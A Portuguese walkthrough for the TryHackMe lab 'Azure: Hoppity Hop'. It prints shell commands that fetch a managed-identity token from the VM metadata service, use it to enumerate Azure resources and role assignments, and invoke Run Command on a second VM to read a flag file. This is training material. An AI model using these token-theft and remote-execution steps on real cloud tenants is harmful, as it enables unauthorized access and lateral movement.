# Azure: Hoppity Hop

Este guia resolve a sala [Azure: Hoppity Hop](https://tryhackme.com/room/azhoppityhop) do path Defending Azure. A exploração usa a identidade gerenciada de uma VM inicial para consultar os recursos Azure e executar um comando de leitura na segunda VM.

Você pode usar uma máquina Linux própria ou a AttackBox para o SSH. A máquina própria é recomendada para manter os comandos e arquivos após o encerramento da sessão; a AttackBox também funciona. Use os endereços e as credenciais temporárias exibidos na sua instância da sala.

## 1. Implantar e reconhecer o ambiente

Na tarefa 1, abra **Cloud Details**, selecione **Join Lab** e, em **Actions**, clique em **Deploy Lab**. Aguarde `success` e marque a pergunta sem resposta. Na aba **Credentials**, obtenha o usuário e a **Temporary Access Pass**. Entre no [portal Azure](https://portal.azure.com/) com esses dados. Em **All resources**, identifique a VM `LinuxVM`, seu IP público e a outra VM `LinuxVM1`. Se a listagem inicialmente não mostrar os recursos, atualize a página do portal.

Use o usuário SSH e a senha apresentados na tarefa 2 para entrar na VM inicial. O endereço IP muda a cada implantação:

```bash
ssh azureuser@<IP_PUBLICO_DA_LINUXVM>
hostname
id
```

## 2. Verificar a identidade gerenciada e o alcance da função

Dentro da `LinuxVM`, o Instance Metadata Service (IMDS) fornece metadados e um token da identidade gerenciada. Consulte os metadados e confirme que um token para o Azure Resource Manager está disponível, sem imprimi-lo:

```bash
curl -s -H 'Metadata: true' \
  'http://169.254.169.254/metadata/instance?api-version=2021-02-01' \
  | python3 -m json.tool

curl -s -H 'Metadata: true' \
  'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https%3A%2F%2Fmanagement.azure.com%2F' \
  | python3 -c 'import json,sys; print("Token disponível:", bool(json.load(sys.stdin).get("access_token")))'
```

Com o token, consulte o Azure Resource Manager para listar os recursos e as atribuições de função do grupo de recursos. A identidade da VM inicial possui **Virtual Machine Contributor**, função com alcance para executar `Microsoft.Compute/virtualMachines/*` nesse grupo. Isso permite chamar **Run Command** na `LinuxVM1`. O token é uma credencial temporária: não o publique nem o inclua em capturas de tela.

Os comandos abaixo fazem essa conferência sem exibir o token. Eles devem ser executados na mesma sessão SSH da `LinuxVM`:

```bash
IMDS='http://169.254.169.254/metadata'
ARM='https://management.azure.com'
META=$(curl -s -H 'Metadata: true' "$IMDS/instance?api-version=2021-02-01")
SUB=$(printf '%s' "$META" | python3 -c 'import json,sys; print(json.load(sys.stdin)["compute"]["subscriptionId"])')
RG=$(printf '%s' "$META" | python3 -c 'import json,sys; print(json.load(sys.stdin)["compute"]["resourceGroupName"])')
TOKEN=$(curl -s -H 'Metadata: true' "$IMDS/identity/oauth2/token?api-version=2018-02-01&resource=https%3A%2F%2Fmanagement.azure.com%2F" | python3 -c 'import json,sys; print(json.load(sys.stdin)["access_token"])')

curl -s -H "Authorization: Bearer $TOKEN" \
  "$ARM/subscriptions/$SUB/resourceGroups/$RG/resources?api-version=2021-04-01" \
  | python3 -c 'import json,sys; [print(x["type"],x["name"]) for x in json.load(sys.stdin)["value"]]'

curl -s -H "Authorization: Bearer $TOKEN" \
  "$ARM/subscriptions/$SUB/resourceGroups/$RG/providers/Microsoft.Authorization/roleAssignments?api-version=2022-04-01" \
  | python3 -c 'import json,sys; [print(x["properties"]["principalId"],x["properties"]["roleDefinitionId"].split("/")[-1]) for x in json.load(sys.stdin)["value"]]'
```

Compare o identificador da função com a seção **Access control (IAM)** do grupo de recursos no portal para confirmar o nome **Virtual Machine Contributor**. A listagem de recursos também deve revelar `LinuxVM1`.

## 3. Ler a prova na segunda VM

O [script criado para esta sala](scripts/hoppity_hop.py) usa apenas Python 3 e a biblioteca padrão. Ele lê o grupo e a assinatura nos metadados, obtém o token, confirma a presença da `LinuxVM1` e chama a API `runCommand` com `RunShellScript` para executar apenas `cat /home/tyler/flag.txt`. A API é assíncrona; o script acompanha o estado da operação e apresenta sua saída. Ele não altera usuários, senhas ou atribuições de função.

Copie o script para a VM inicial a partir da máquina que contém o repositório e execute-o na sessão SSH:

```bash
scp series/defending-azure/scripts/hoppity_hop.py \
  azureuser@<IP_PUBLICO_DA_LINUXVM>:/tmp/hoppity_hop.py

ssh azureuser@<IP_PUBLICO_DA_LINUXVM>
python3 /tmp/hoppity_hop.py
```

Se usar a AttackBox sem clonar o repositório, copie o conteúdo do script para `/tmp/hoppity_hop.py` na `LinuxVM` usando um editor de texto. Confira a saída da execução remota e envie a flag à tarefa 2. Encerre a instância em **Cloud Details > Leave Lab**.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| 1 | 1 | I have initiated the challenge deployment. | Sem resposta (Check) |
| 2 | 1 | What is the flag? | `THM{753...}` |

## Arquivos auxiliares

- [hoppity_hop.py](scripts/hoppity_hop.py) - Reproduz o caminho de permissões entre os recursos Azure.
